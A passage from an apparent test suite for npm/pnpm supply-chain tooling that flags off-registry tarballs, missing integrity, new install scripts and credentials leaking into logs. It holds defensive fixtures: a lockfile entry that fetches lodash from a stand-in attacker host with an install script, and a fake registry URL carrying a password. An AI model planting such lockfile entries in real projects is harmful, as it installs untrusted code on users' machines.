  serve(packument('alpha', { '1.0.0': { age: 100 } }), packument('beta', { '1.0.0': { age: 100 } }))
  const out = path.join(repo, '..', `${path.basename(repo)}-du.json`)
  const r = await run('dep-usage.mjs', ['--root', repo, '--json-out', out, '--registry', registry], repo, gitEnv())
  assert.equal(r.code, 0, r.stderr)
  const report = JSON.parse(fs.readFileSync(out, 'utf8'))
  assert.deepEqual([...report.unused, ...report.undecided].map(u => u.name), ['beta'])
})

// ---- dep-coverage, capture: their options

test('dep-coverage and capture refuse an option they do not know and a number that is not one', async () => {
  const dir = tempDir('options')
  const routes = write(path.join(dir, 'routes.json'), ['/'])
  const capture = ['--base', 'http://127.0.0.1:9', '--routes', routes, '--out', path.join(dir, 'shots')]
  const cases = [
    ['dep-coverage.mjs', ['--root', dir, '--pkgs', 'alpha', '--jsonout', path.join(dir, 'cov.json')], /--jsonout: unknown option/],
    ['dep-coverage.mjs', ['--root', dir, '--pkgs', 'alpha', '--min', 'abc'], /--min abc: expected a number/],
    ['capture.mjs', [...capture, '--viewport', '10x10'], /--viewport: unknown option/],
    ['capture.mjs', [...capture, '--warmup', 'abc'], /--warmup abc: expected an integer/],
    ['capture.mjs', [...capture, '--stable-shots', '1.5'], /--stable-shots 1\.5: expected an integer/],
  ]
  // a path cmd.exe cannot be given is refused before any browser session is opened
  if (process.platform === 'win32') cases.push(['capture.mjs', [...capture.slice(0, -1), path.join(dir, '100%', 'shots')], /--out .*cannot be passed through cmd\.exe/])
  for (const [script, args, message] of cases) {
    const r = await run(script, args, dir, fakeBrowser(dir))
    assert.equal(r.code, 2, `${script} ${args.join(' ')}: ${r.stdout}${r.stderr}`)
    assert.match(r.stderr, message)
  }
  assert.equal(fs.existsSync(path.join(dir, 'opened')), false, 'no browser session was opened')
})

// An environment whose only "playwright-cli" is a stand-in: no browser is ever started. `open` leaves a file named
// "opened" in dir; `run-code` writes the screenshot it is asked for, then answers as capture.mjs's page function does,
// or fails when the route is /boom.
function fakeBrowser(dir) {
  const bin = path.join(dir, 'bin'), stub = path.join(bin, 'stub.cjs')
  write(stub, `const fs = require('fs')
const file = (process.argv.find(a => a.startsWith('--filename=')) || '').slice(11)
if (!file) { if (process.argv.includes('open')) fs.writeFileSync(${JSON.stringify(path.join(dir, 'opened'))}, ''); process.exit(0) }
const P = JSON.parse(/const P = (.*);/.exec(fs.readFileSync(file, 'utf8'))[1])
fs.writeFileSync(P.shot, P.url)
if (P.url.endsWith('/boom')) { console.error('page crashed'); process.exit(1) }
console.log(JSON.stringify({ browser: 'stub', url: P.url, status: 200, title: '', fontsStatus: '', shots: 1, stable: true, console: [], pageErrors: [], failedRequests: [], badResponses: [], aria: '- main', text: P.url, layout: [['path']] }))
`)
  write(path.join(bin, 'playwright-cli.cmd'), `@"${process.execPath}" "${stub}" %*\r\n`)
  write(path.join(bin, 'playwright-cli'), `#!/bin/sh\nexec "${process.execPath}" "${stub}" "$@"\n`)
  fs.chmodSync(path.join(bin, 'playwright-cli'), 0o755)
  return { ...Object.fromEntries(Object.entries(process.env).filter(([k]) => k.toUpperCase() !== 'PATH')), PATH: bin }
}

test('capture writes its report when a capture fails after its screenshot, and keeps nothing of an earlier run', async () => {
  const dir = tempDir('capture')
  const out = path.join(dir, 'shots')
  const routes = write(path.join(dir, 'routes.json'), ['/', '/boom'])
  // left by an earlier run into the same --out
  write(path.join(out, '10x10', 'boom.aria.yml'), 'stale\n')
  const r = await run('capture.mjs', ['--base', 'http://127.0.0.1:9', '--routes', routes, '--out', out, '--viewports', '10x10', '--no-warmup'], dir, fakeBrowser(dir))
  assert.equal(r.code, 1, r.stdout + r.stderr)
  const report = JSON.parse(fs.readFileSync(path.join(out, 'report.json'), 'utf8'))
  assert.deepEqual(report.captures.map(c => `${c.route} ${c.ok}`), ['index true', 'boom false'])
  assert.deepEqual(report.routeIssues, [])
  assert.deepEqual(fs.readdirSync(path.join(out, '10x10')).sort(), ['boom.png', 'index.aria.yml', 'index.layout.json', 'index.png', 'index.txt'])
  assert.equal(fs.existsSync(path.join(out, '.runcode')), false)
})

// ---- bot-prs: a registry it cannot read is not "not on the registry"

test('bot-prs never calls eligible a PR whose versions the registry would not give', async () => {
  const bots = await import(pathToFileURL(path.join(SCRIPTS, 'bot-prs.mjs')).href)
  const age = await bots.ageOf('alpha', '^1.1.0', async () => ({ unreadable: 'HTTP 503 on http://127.0.0.1/alpha' }), NOW)
  assert.equal(age.unreadable, true)
  assert.equal(age.ageDays, null)
  assert.match(bots.verdictOf([{ pkg: 'alpha', ...age }], 7), /^UNREADABLE: registre illisible — à examiner à la main \(alpha@1\.1\.0\)/)
  // a bad cooldown stops before any gh call
  const r = await run('bot-prs.mjs', ['-R', 'acme/demo', '--cooldown-days', 'abc'])
  assert.equal(r.code, 2, r.stderr)
  assert.match(r.stderr, /--cooldown-days abc/)
})

// ---- apply-lot: what it refuses at the start

test('apply-lot refuses an --allow without its version, and a baseline that is not there', async () => {
  const p = lotProject()
  for (const allow of ['lodash', '@scope/x', 'alpha@']) {
    const r = await applyLot(p, ['--lot', 'A', '--kind', 'C', '--set', 'alpha@1.1.0', '--allow', allow])
    assert.equal(r.code, 2, `${allow}: ${r.stdout}${r.stderr}`)
    assert.match(r.stderr, /expected name@version/)
  }
  const r = await applyLot(p, ['--lot', 'A', '--kind', 'A', '--set', 'alpha@1.1.0', '--baseline', path.join(p.repo, '..', 'no-such-gate.json')])
  assert.equal(r.code, 2, r.stdout + r.stderr)
  assert.match(r.stderr, /--baseline .*file not found/)
  assert.equal(git(p.repo, ['status', '--porcelain']), '')
})

test('apply-lot takes a gate that exits 2 for a usage error, restored and not bisected', { timeout: 300_000 }, async t => {
  if (!secureRegistry) return t.skip('openssl not found: no HTTPS registry')
  serve(published('alpha', { '1.0.0': { age: 300 } }))
  const repo = gateProject()
  write(path.join(repo, '.gitignore'), 'node_modules/\n')
  write(path.join(repo, 'package.json'), { name: 'demo', version: '1.0.0', dependencies: { alpha: '^1.0.0' } })
  await npm(repo, 'install --package-lock-only --ignore-scripts --no-audit', secureRegistry)
  git(repo, ['add', '-A'])
  git(repo, ['commit', '-q', '-m', 'deps'])
  // a step the gate refuses to run (it would fix files): gate.mjs exits 2
  const p = { repo, gateFile: write(path.join(repo, '..', `${path.basename(repo)}-gate.json`), { steps: [{ name: 'lint', cmd: 'npx eslint . --fix', quick: true }] }), art: path.join(repo, '..', `${path.basename(repo)}-art`) }
  serve(published('alpha', { '1.0.0': { age: 300 }, '1.1.0': { age: 30 } }))
  const head = git(repo, ['rev-parse', 'HEAD'])
  const r = await applyLot(p, ['--lot', 'A', '--kind', 'A', '--set', 'alpha@1.1.0', '--bisect'], secureRegistry)
  assert.equal(r.code, 2, r.stdout + r.stderr)
  const v = verdictOf(p.art, 'A')
  assert.equal(v.status, 'usage-error', JSON.stringify(v))
  assert.equal(v.step, 'usage:gate')
  assert.match(v.reason, /modifies files/)
  assert.equal(v.bisect, undefined)
  assert.equal(git(repo, ['rev-parse', 'HEAD']), head)
  assert.equal(git(repo, ['status', '--porcelain']), '')
})

// ---- numbers and values on the command line: never a silent default, never NaN

test('a cooldown that is not a number, or an option left without its value, is a usage error', async () => {
  const args = await import(pathToFileURL(path.join(SCRIPTS, 'lib', 'args.mjs')).href)
  const parsed = args.parseArgs(['--all=false', '--verify-registry', '--x=no', 'file'], { values: ['format'], flags: ['all', 'verify-registry', 'x'] })
  assert.equal(parsed.flag('all'), false)
  assert.equal(parsed.flag('verify-registry'), true)
  assert.equal(parsed.flag('x'), false)
  assert.deepEqual(parsed.positionals, ['file'])

  const dir = tempDir('numbers')
  const before = write(path.join(dir, 'before.json'), BEFORE)
  // a misspelt option, a fractional cooldown and an empty registry are usage errors too, never a silent default
  for (const extra of [['--cooldown-days', 'abc'], ['--cooldown-days', '-1'], ['--cooldown-days', '1.5'], ['--cooldown-days'], ['--format'], ['--verify-registy'], ['--cooldown', '3'], ['--registry=']]) {
    const r = await run('lockfile-diff.mjs', [before, before, '--verify-registry', '--registry', registry, ...extra])
    assert.equal(r.code, 2, `${extra.join(' ')}: ${r.stdout}${r.stderr}`)
  }
  const pick = await run('pick-versions.mjs', [path.join(dir, 'package.json'), '--cooldown-days', 'abc'])
  assert.equal(pick.code, 2, pick.stderr)
  assert.match(pick.stderr, /--cooldown-days abc/)
  const next = write(path.join(dir, 'next.json'), BEFORE)
  for (const extra of [['--cooldown-days', 'abc'], ['--cooldown-days']]) {
    const msg = await run('commit-msg.mjs', ['--prev', before, '--next', next, '--lot', 'A', '--registry', registry, ...extra])
    assert.equal(msg.code, 2, msg.stdout + msg.stderr)
  }
  const p = lotProject()
  for (const extra of [['--cooldown-days', 'abc'], ['--cooldown-days']]) {
    const lot = await run('apply-lot.mjs', ['--wt', p.repo, '--art', p.art, '--gate', p.gateFile, '--lot', 'A', '--kind', 'A', '--set', 'alpha@1.1.0', ...extra], p.repo, { ...gitEnv(), ...npmEnv() })
    assert.equal(lot.code, 2, lot.stdout + lot.stderr)
    assert.match(lot.stderr, /--cooldown-days/)
  }
})

// ---- report-draft: the "…" counts entries, not codes

test('report-draft lists ten off-registry entries without "…" when each carries two codes', async () => {
  const art = tempDir('report-offreg')
  const entries = Array.from({ length: 10 }, (_, i) => `tool${i}@1.0.0`)
  write(path.join(art, 'lockdiff.json'), { summary: { critical: 0, high: 0, newNames: 0, added: 0, removed: 0 },
    preexistingResolved: entries.flatMap(pkg => ['resolved-not-https', 'resolved-off-registry'].map(code => ({ pkg, code, resolved: `git+ssh://git@github.com/acme/${pkg}.git` }))) })
  const out = path.join(art, 'REPORT.draft.md')
  const r = await run('report-draft.mjs', ['--art', art, '--out', out])
  assert.equal(r.code, 0, r.stderr)
  const line = fs.readFileSync(out, 'utf8').split('\n').find(l => l.includes('hors registre'))
  assert.match(line, /tool9@1\.0\.0/)
  assert.doesNotMatch(line, /…/)
})

// ---- serve: a server that never answers is stopped with what it started

test('serve gives up on a server that listens but never answers, and leaves the port free', { timeout: 120_000 }, async () => {
  const dir = tempDir('serve-mute')
  const servers = path.join(dir, 'servers')
  // accepts connections, never answers HTTP
  write(path.join(dir, 'mute.js'), 'require("net").createServer(() => {}).listen(Number(process.env.PORT), "127.0.0.1")\n')
  const r = await run('serve.mjs', ['start', '--name', 'mute', '--dir', servers, '--cwd', dir, '--cmd', 'node mute.js', '--timeout-s', '2'], dir)
  assert.equal(r.code, 1, r.stdout + r.stderr)
  assert.match(r.stderr, /no answer before timeout/)
  const rec = JSON.parse(fs.readFileSync(path.join(servers, 'mute.json'), 'utf8'))
  assert.ok(rec.stoppedAt)
  assert.equal(rec.portFreed, true, JSON.stringify(rec))
})

// ---- lockfile-diff: an entry from git or another host is never looked up by name on the registry

test('lockfile-diff --verify-registry does not look an off-registry entry up by name, unchanged or new', async () => {
  serve(packument('alpha', { '1.0.0': { age: 100 } }))
  const dir = tempDir('offreg-verify')
  const fromGit = 'git+ssh://git@github.com/acme/tool.git#0123456789abcdef0123456789abcdef01234567'
  const deps = { dependencies: { alpha: '^1.0.0', tool: 'github:acme/tool' } }
  const base = { 'node_modules/alpha': entry('alpha', '1.0.0', { resolved: undefined }), 'node_modules/tool': { version: '1.0.0', resolved: fromGit } }
  const lock = write(path.join(dir, 'base.json'), npmLock(deps, base))
  // Phase 2: the whole base, checked against the registry
  const all = await run('lockfile-diff.mjs', [lock, lock, '--verify-registry', '--all', '--registry', registry, '--cooldown-days', '7', '--format', 'json'])
  assert.equal(all.code, 0, all.stdout + all.stderr)
  const report = JSON.parse(all.stdout)
  assert.ok(codes(report).some(f => f.startsWith('info preexisting-off-registry')), codes(report).join('\n'))
  assert.deepEqual(report.verified.map(v => v.pkg), ['alpha@1.0.0'])
  // a git entry added by the change: its source is the finding, not "missing from the registry"
  const added = write(path.join(dir, 'added.json'), npmLock(deps, { ...base, 'node_modules/gadget': { version: '0.1.0', resolved: 'git+ssh://git@github.com/acme/gadget.git#89abcdef0123456789abcdef0123456789abcdef' } }))
  const r = await run('lockfile-diff.mjs', [lock, added, '--verify-registry', '--registry', registry, '--cooldown-days', '7', '--format', 'json'])
  assert.equal(r.code, 3, r.stdout + r.stderr)
  const found = codes(JSON.parse(r.stdout))
  assert.ok(found.includes('high resolved-off-registry gadget@0.1.0'), found.join('\n'))
  assert.ok(!found.some(f => f.startsWith('critical')), found.join('\n'))
})

// ---- lockfile-diff: a pnpm tarball goes through the same checks as an npm one

test('lockfile-diff checks a pnpm tarball like an npm one: https, name and version in the path', async () => {
  const dir = tempDir('pnpm-tarball')
  const lock = packages => [
    "lockfileVersion: '9.0'",
    '',
    'importers:',
    '',
    '  .:',
    '    dependencies:',
    '      lodash:',
    '        specifier: ^4.17.21',
    '        version: 4.17.21',
    '',
    'packages:',
    '',
    ...packages,
    '',
  ].join('\n')
  const plain = write(path.join(dir, 'plain', 'pnpm-lock.yaml'), lock(['  lodash@4.17.21:', '    resolution: {tarball: http://registry.npmjs.org/lodash/-/lodash-4.17.21.tgz}']))
  const same = await run('lockfile-diff.mjs', [plain, plain, '--format', 'json'])
  assert.equal(same.code, 3, same.stdout)
  const report = JSON.parse(same.stdout)
  assert.ok(codes(report).includes('high resolved-not-https lodash@4.17.21'), codes(report).join('\n'))
  assert.deepEqual(report.preexistingResolved, [])
  const empty = write(path.join(dir, 'empty', 'pnpm-lock.yaml'), lock([]))
  const evil = write(path.join(dir, 'evil', 'pnpm-lock.yaml'), lock(['  lodash@4.17.21:', '    resolution: {tarball: https://registry.npmjs.org/evil/-/evil-1.0.0.tgz}']))
  const added = await run('lockfile-diff.mjs', [empty, evil, '--format', 'json'])
  assert.equal(added.code, 3, added.stdout)
  assert.ok(codes(JSON.parse(added.stdout)).includes('critical resolved-name-version-mismatch lodash@4.17.21'), added.stdout)
})

// ---- bot-prs: an age the registry does not give is never "old enough"

test('bot-prs never calls eligible a PR whose version age is unknown', async () => {
  const bots = await import(pathToFileURL(path.join(SCRIPTS, 'bot-prs.mjs')).href)
  const doc = packument('alpha', { '1.0.0': { age: 100 }, '1.1.0': { age: 30 }, '1.2.0': { age: 20 } })
  delete doc.time['1.1.0']
  doc.time['1.2.0'] = 'not a date'
  const reader = async () => doc
  for (const spec of ['^1.1.0', '1.2.0', '9.9.9']) {
    const age = await bots.ageOf('alpha', spec, reader, NOW)
    assert.equal(age.ageDays, null, `${spec}: ${JSON.stringify(age)}`)
    assert.match(bots.verdictOf([{ pkg: 'alpha', ...age }], 7), /^UNKNOWN: âge inconnu — à examiner à la main \(alpha@/, spec)
  }
  // without a time field at all, and an age that is not a number
  const bare = await bots.ageOf('alpha', '1.0.0', async () => ({ ...doc, time: undefined }), NOW)
  assert.match(bots.verdictOf([{ pkg: 'alpha', ...bare }], 7), /^UNKNOWN/)
  assert.match(bots.verdictOf([{ pkg: 'alpha', version: '1.0.0', ageDays: NaN }], 7), /^UNKNOWN/)
  assert.match(bots.verdictOf([{ pkg: 'alpha', version: '1.0.0', ageDays: 100 }], 7), /^eligible/)
})

// ---- the registry: an empty value is an error, and the configured one is logged without its credentials

test('an empty --registry is a usage error, and apply-lot logs the configured registry without its credentials', async () => {
  const dir = tempDir('empty-registry')
  const before = write(path.join(dir, 'before.json'), BEFORE)
  for (const [script, args] of [['lockfile-diff.mjs', [before, before]], ['commit-msg.mjs', ['--prev', before, '--next', before, '--lot', 'A']], ['bot-prs.mjs', ['-R', 'acme/demo']], ['dep-usage.mjs', ['--root', dir]]]) {
    const r = await run(script, [...args, '--registry', ''])
    assert.equal(r.code, 2, `${script}: ${r.stdout}${r.stderr}`)
    assert.match(r.stderr, /--registry/, script)
  }
  const p = lotProject()
  const empty = await applyLot(p, ['--lot', 'A', '--kind', 'A', '--set', 'alpha@1.1.0', '--registry', ''])
  assert.equal(empty.code, 2, empty.stdout + empty.stderr)
  // no --registry: apply-lot asks the package manager, whose answer here carries a password (npm itself refuses to
  // print such a value, another tool may not: a stand-in npm answers); only the cleaned URL reaches its files. The lot
  // stops at set-specs, before any other npm command.
  const bin = tempDir('fake-npm')
  write(path.join(bin, 'npm'), `#!/bin/sh\necho '${registry.replace('http://', 'http://someone:s3cr3t-token@')}'\n`)
  fs.chmodSync(path.join(bin, 'npm'), 0o755)
  const env = { ...gitEnv(), ...npmEnv() }
  const pathKey = Object.keys(env).find(k => k.toUpperCase() === 'PATH')
  env[pathKey] = bin + path.delimiter + env[pathKey]
  const r = await run('apply-lot.mjs', ['--wt', p.repo, '--art', p.art, '--gate', p.gateFile, '--cooldown-days', '7', '--lot', 'A', '--kind', 'A', '--set', 'alpha@1.1.0,multi@2.1.0'], p.repo, env)
  assert.equal(r.code, 1, r.stdout + r.stderr)
  const v = verdictOf(p.art, 'A')
  assert.equal(v.registry, registry)
  for (const f of ['apply.log', 'verdict.json']) assert.doesNotMatch(fs.readFileSync(path.join(p.art, 'A', f), 'utf8'), /s3cr3t/, f)
})

// ---- flaky-ab: a signal stops the measure after the running command, and HEAD is put back

test('flaky-ab stops on a signal received while a command runs, without counting it, and restores HEAD', async () => {
  const repo = gateProject()
  const marker = path.join(repo, '..', `${path.basename(repo)}-started`)
  write(path.join(repo, 'slow.js'), 'require("fs").writeFileSync(process.env.FLAKY_MARK, "x"); setTimeout(() => process.exit(1), 400)\n')
  write(path.join(repo, 'package.json'), { name: 'demo', version: '1.0.0' })
  git(repo, ['add', '-A'])
  git(repo, ['commit', '-q', '-m', 'base'])
  write(path.join(repo, 'package.json'), { name: 'demo', version: '1.0.1' })
  git(repo, ['add', '-A'])
  git(repo, ['commit', '-q', '-m', 'after'])
  // the "signal" is raised inside flaky-ab's own process once the measured command has started: the handler a real
  // SIGINT reaches, on every platform (a signal sent from outside is a hard kill on Windows)
  const preload = write(path.join(repo, '..', `${path.basename(repo)}-signal.mjs`), [
    "import fs from 'node:fs'",
    "const t = setInterval(() => { if (fs.existsSync(process.env.FLAKY_MARK)) { clearInterval(t); process.emit('SIGINT', 'SIGINT') } }, 20)",
    't.unref()',
    '',
  ].join('\n'))
  const out = path.join(repo, '..', `${path.basename(repo)}-flaky`)
  const args = ['--wt', repo, '--variants', 'base=HEAD~1,after=HEAD', '--out', out, '--cmd', 'node slow.js', '--n', '3', '--rounds', '1', '--files', 'package.json', '--install', 'true']
  let r
  try {
    const { stdout, stderr } = await execFileP(process.execPath, ['--import', pathToFileURL(preload).href, path.join(SCRIPTS, 'flaky-ab.mjs'), ...args], { cwd: repo, env: { ...gitEnv(), FLAKY_MARK: marker }, encoding: 'utf8', timeout: 60_000 })
    r = { code: 0, stdout, stderr }
  } catch (e) {
    if (typeof e.code !== 'number') throw e
    r = { code: e.code, stdout: e.stdout, stderr: e.stderr }
  }
  assert.equal(r.code, 130, r.stdout + r.stderr)
  assert.match(r.stderr, /interrupted \(SIGINT\): HEAD restored/)
  // the interrupted command (it exits 1) is not counted: no round was recorded
  assert.doesNotMatch(r.stdout, /round 1/)
  assert.equal(fs.existsSync(path.join(out, 'flaky-ab.json')), false)
  assert.equal(git(repo, ['status', '--porcelain']), '')
})

// ---- apply-lot: the rest of a bisection that exits 2 is a usage error, not an abandoned lot

test('apply-lot reports a usage error when the rest of a bisection exits 2, and report-draft lists it', { timeout: 300_000 }, async t => {
  if (!secureRegistry) return t.skip('openssl not found: no HTTPS registry')
  serve(published('alpha', { '1.0.0': { age: 300 } }), published('beta', { '2.0.0': { age: 300 } }))
  const repo = gateProject()
  const gateFile = path.join(repo, '..', `${path.basename(repo)}-gate.json`)
  write(path.join(repo, '.gitignore'), 'node_modules/\n')
  write(path.join(repo, 'package.json'), { name: 'demo', version: '1.0.0', dependencies: { alpha: '^1.0.0', beta: '^2.0.0' } })
  // red with the new alpha; green without it, but it then leaves a gate.json that gate.mjs refuses (exit 2) for the
  // next run: the commit of the rest
  write(path.join(repo, 'step.js'), [
    "const fs = require('fs')",
    "if (JSON.parse(fs.readFileSync('package.json', 'utf8')).dependencies.alpha.includes('1.1.0')) { console.error('1 test failed'); process.exit(1) }",
    `fs.writeFileSync(${JSON.stringify(gateFile)}, JSON.stringify({ steps: [{ name: 'lint', cmd: 'npx eslint . --fix', quick: true }] }))`,
    '',
  ].join('\n'))
  await npm(repo, 'install --package-lock-only --ignore-scripts --no-audit', secureRegistry)
  git(repo, ['add', '-A'])
  git(repo, ['commit', '-q', '-m', 'deps'])
  write(gateFile, { steps: [{ name: 'test', cmd: 'node step.js', quick: true }] })
  const p = { repo, gateFile, art: path.join(repo, '..', `${path.basename(repo)}-art`) }
  serve(published('alpha', { '1.0.0': { age: 300 }, '1.1.0': { age: 30 } }), published('beta', { '2.0.0': { age: 300 }, '2.1.0': { age: 30 } }))
  const head = git(repo, ['rev-parse', 'HEAD'])
  const r = await applyLot(p, ['--lot', 'A', '--kind', 'A', '--set', 'alpha@1.1.0,beta@2.1.0', '--bisect'], secureRegistry)
  assert.equal(r.code, 2, r.stdout + r.stderr)
  const v = verdictOf(p.art, 'A')
  assert.equal(v.status, 'usage-error', JSON.stringify(v))
  assert.match(v.step, /^usage:/)
  assert.equal(v.final.lot, 'A~rest')
  assert.equal(git(repo, ['rev-parse', 'HEAD']), head)
  assert.equal(git(repo, ['status', '--porcelain']), '')
  const out = path.join(p.art, 'REPORT.draft.md')
  const draft = await run('report-draft.mjs', ['--art', p.art, '--out', out])
  assert.equal(draft.code, 0, draft.stderr)
  assert.match(fs.readFileSync(out, 'utf8'), /Lot A en erreur d'usage/)
})

// ---- apply-lot: a lot whose relock fails is bisected like any red lot

test('apply-lot bisects a lot whose relock fails, and commits what resolves', { timeout: 300_000 }, async t => {
  if (!secureRegistry) return t.skip('openssl not found: no HTTPS registry')
  serve(published('alpha', { '1.0.0': { age: 300 } }), published('beta', { '2.0.0': { age: 300 } }))
  const repo = gateProject()
  write(path.join(repo, '.gitignore'), 'node_modules/\n')
  write(path.join(repo, 'package.json'), { name: 'demo', version: '1.0.0', dependencies: { alpha: '^1.0.0', beta: '^2.0.0' } })
  await npm(repo, 'install --package-lock-only --ignore-scripts --no-audit', secureRegistry)
  git(repo, ['add', '-A'])
  git(repo, ['commit', '-q', '-m', 'deps'])
  const p = { repo, gateFile: write(path.join(repo, '..', `${path.basename(repo)}-gate.json`), { steps: [{ name: 'test', cmd: 'node ok.js', quick: true }] }), art: path.join(repo, '..', `${path.basename(repo)}-art`) }
  // alpha 1.1.0 is not published: the relock of the whole lot fails, beta alone resolves
  serve(published('alpha', { '1.0.0': { age: 300 } }), published('beta', { '2.0.0': { age: 300 }, '2.1.0': { age: 30 } }))
  const r = await applyLot(p, ['--lot', 'A', '--kind', 'A', '--set', 'alpha@1.1.0,beta@2.1.0', '--bisect'], secureRegistry)
  const v = verdictOf(p.art, 'A')
  assert.equal(r.code, 0, r.stdout + r.stderr + JSON.stringify(v))
  assert.equal(v.status, 'bisected', JSON.stringify(v))
  assert.match(JSON.stringify(v.bisect), /alpha@1\.1\.0/)
  assert.equal(git(repo, ['status', '--porcelain']), '')
  assert.match(git(repo, ['show', 'HEAD:package.json']), /"beta": "\^2\.1\.0"/)
  assert.match(git(repo, ['show', 'HEAD:package.json']), /"alpha": "\^1\.0\.0"/)
})

// ---- lockfile-diff: every node_modules place of a name@version is checked

const diffOf = async (beforeLock, afterLock, extra = []) => {
  const dir = tempDir('places')
  const r = await run('lockfile-diff.mjs', [write(path.join(dir, 'before.json'), beforeLock), write(path.join(dir, 'after.json'), afterLock), '--format', 'json', ...extra])
  return { ...r, report: r.stdout ? JSON.parse(r.stdout) : null }
}

test('lockfile-diff checks every place of a name@version, not only the first one', async () => {
  const deps = { dependencies: { lodash: '^4.17.21', foo: '1.0.0' } }
  const base = { 'node_modules/lodash': entry('lodash', '4.17.21'), 'node_modules/foo': entry('foo', '1.0.0') }
  // the auditor's reproduction: a second place of lodash@4.17.21, on another host, without integrity, with an install script
  const evil = { ...base, 'node_modules/foo/node_modules/lodash': { version: '4.17.21', resolved: 'https://evil.example/lodash.tgz', hasInstallScript: true } }
  const a = await diffOf(npmLock(deps, base), npmLock(deps, evil))
  assert.equal(a.code, 3, a.stdout + a.stderr)
  const found = codes(a.report)
  for (const c of ['critical resolved-conflict-inside-lockfile lodash@4.17.21', 'high resolved-off-registry lodash@4.17.21', 'high missing-integrity lodash@4.17.21', 'high gains-install-script lodash@4.17.21']) assert.ok(found.includes(c), `${c}: ${found.join(' | ')}`)
  assert.ok(a.report.findings.some(f => f.code === 'resolved-off-registry' && f.detail.includes('[node_modules/foo/node_modules/lodash]')), JSON.stringify(a.report.findings))
  // the same lockfile checked alone (--all, Phase 2): the conflict stays critical
  const all = await diffOf(npmLock(deps, evil), npmLock(deps, evil), ['--all'])
  assert.equal(all.code, 3, all.stdout)
  assert.ok(codes(all.report).includes('critical resolved-conflict-inside-lockfile lodash@4.17.21'), codes(all.report).join(' | '))

  // same URL, two integrities that contradict each other: critical
  const twoInts = { ...base, 'node_modules/foo/node_modules/lodash': entry('lodash', '4.17.21', { integrity: sri('lodash', '4.17.21', 'other bytes') }) }
  const b = await diffOf(npmLock(deps, base), npmLock(deps, twoInts))
  assert.equal(b.code, 3, b.stdout)
  assert.ok(codes(b.report).includes('critical integrity-conflict-inside-lockfile lodash@4.17.21'), codes(b.report).join(' | '))

  // same URL, one place without integrity: never silent
  const bare = { ...base, 'node_modules/foo/node_modules/lodash': { version: '4.17.21', resolved: tarball('lodash', '4.17.21') } }
  const c = await diffOf(npmLock(deps, base), npmLock(deps, bare))
  assert.equal(c.code, 3, c.stdout)
  assert.ok(codes(c.report).includes('high missing-integrity lodash@4.17.21'), codes(c.report).join(' | '))

  // same URL and integrity, a new install script on the second place only
  const script = { ...base, 'node_modules/foo/node_modules/lodash': entry('lodash', '4.17.21', { hasInstallScript: true }) }
  const d = await diffOf(npmLock(deps, base), npmLock(deps, script))
  assert.equal(d.code, 3, d.stdout)
  assert.ok(codes(d.report).some(x => /^high (gains-install-script|new-package-with-install-script|install-script-changed) lodash@4\.17\.21$/.test(x)), codes(d.report).join(' | '))

  // an unchanged off-registry place (same path, same resolved at the base) is information, once
  const git = { ...base, 'node_modules/foo/node_modules/lodash': { version: '4.17.21', resolved: 'git+ssh://git@github.com/acme/lodash.git#abc' } }
  const e = await diffOf(npmLock(deps, git), npmLock(deps, { ...git, 'node_modules/bar': entry('bar', '1.0.0') }))
  assert.ok(!codes(e.report).some(x => /resolved-off-registry|resolved-not-https/.test(x)), codes(e.report).join(' | '))
  assert.ok(codes(e.report).some(x => x.startsWith('info preexisting-off-registry')), codes(e.report).join(' | '))
})

test('lockfile-diff reads an undecodable tarball path as not a URL, and a registry under a path as its own', async () => {
  const deps = { dependencies: { foo: '1.0.0' } }
  const bad = await diffOf(npmLock(deps, {}), npmLock(deps, { 'node_modules/foo': entry('foo', '1.0.0', { resolved: 'https://registry.npmjs.org/foo/-/foo-%E0.tgz' }) }))
  assert.equal(bad.code, 3, bad.stdout + bad.stderr)
  assert.ok(codes(bad.report).includes('high resolved-not-a-url foo@1.0.0'), codes(bad.report).join(' | '))
  // a registry served under /npm/: a tarball elsewhere on the same host is off the registry, one under it is checked
  const reg = 'https://packages.example/npm/'
  const outside = await diffOf(npmLock(deps, {}), npmLock(deps, { 'node_modules/foo': entry('foo', '1.0.0', { resolved: 'https://packages.example/other/foo/-/foo-1.0.0.tgz' }) }), ['--registry', reg])
  assert.ok(codes(outside.report).includes('high resolved-off-registry foo@1.0.0'), codes(outside.report).join(' | '))
  const inside = await diffOf(npmLock(deps, {}), npmLock(deps, { 'node_modules/foo': entry('foo', '1.0.0', { resolved: 'https://packages.example/npm/foo/-/foo-1.0.0.tgz' }) }), ['--registry', reg])
  assert.ok(!codes(inside.report).some(x => /resolved-/.test(x)), codes(inside.report).join(' | '))
})

test('lockfile-diff --verify-registry never looks a bundled entry up', async () => {
  serve(packument('wrap', { '1.0.0': { age: 100 } }))
  const deps = { dependencies: { wrap: '1.0.0' } }
  const lock = npmLock(deps, { 'node_modules/wrap': localEntry('wrap', '1.0.0', { bundleDependencies: ['inner'] }), 'node_modules/wrap/node_modules/inner': { version: '2.0.0', inBundle: true } })
  const r = await diffOf(lock, lock, ['--all', '--verify-registry', '--registry', registry, '--cooldown-days', '7'])
  assert.ok(!codes(r.report).some(x => /inner/.test(x)), codes(r.report).join(' | '))
  assert.ok(r.report.verified.some(v => v.pkg === 'wrap@1.0.0'), JSON.stringify(r.report.verified))
})

test('lockfile-diff looks a pnpm tarball entry up by its version, never by its URL', async () => {
  serve(packument('foo', { '1.0.0': { age: 100 } }))
  const dir = tempDir('pnpm-url-key')
  const tar = `${registry}foo/-/foo-1.0.0.tgz`
  const lock = write(path.join(dir, 'pnpm-lock.yaml'), [
    "lockfileVersion: '9.0'", '', 'importers:', '', '  .:', '    dependencies:', '      foo:', `        specifier: ${tar}`, `        version: ${tar}`, '',
    'packages:', '', `  foo@${tar}:`, `    resolution: {tarball: ${tar}, integrity: ${sri('foo', '1.0.0')}}`, '    version: 1.0.0', '',
    'snapshots:', '', `  foo@${tar}: {}`, '',
  ].join('\n'))
  const r = await run('lockfile-diff.mjs', [lock, lock, '--all', '--verify-registry', '--registry', registry, '--cooldown-days', '7', '--format', 'json'])
  const report = JSON.parse(r.stdout)
  assert.ok(!report.findings.some(f => f.level === 'critical'), JSON.stringify(report.findings))
  assert.ok(!report.findings.some(f => /^version-(not-a-version|from-tarball)$/.test(f.code)), JSON.stringify(report.findings))
  assert.ok(report.verified.some(v => v.pkg === 'foo@1.0.0'), JSON.stringify(report.verified))
})

// ---- lockfile-diff: an entry on the registry without a semver version is checked by its tarball's, or refused

test('lockfile-diff checks a non-semver version by its tarball\'s file name, and refuses one it cannot check', async () => {
  // 2.0.0: one day old, a new postinstall, other bytes than the registry's
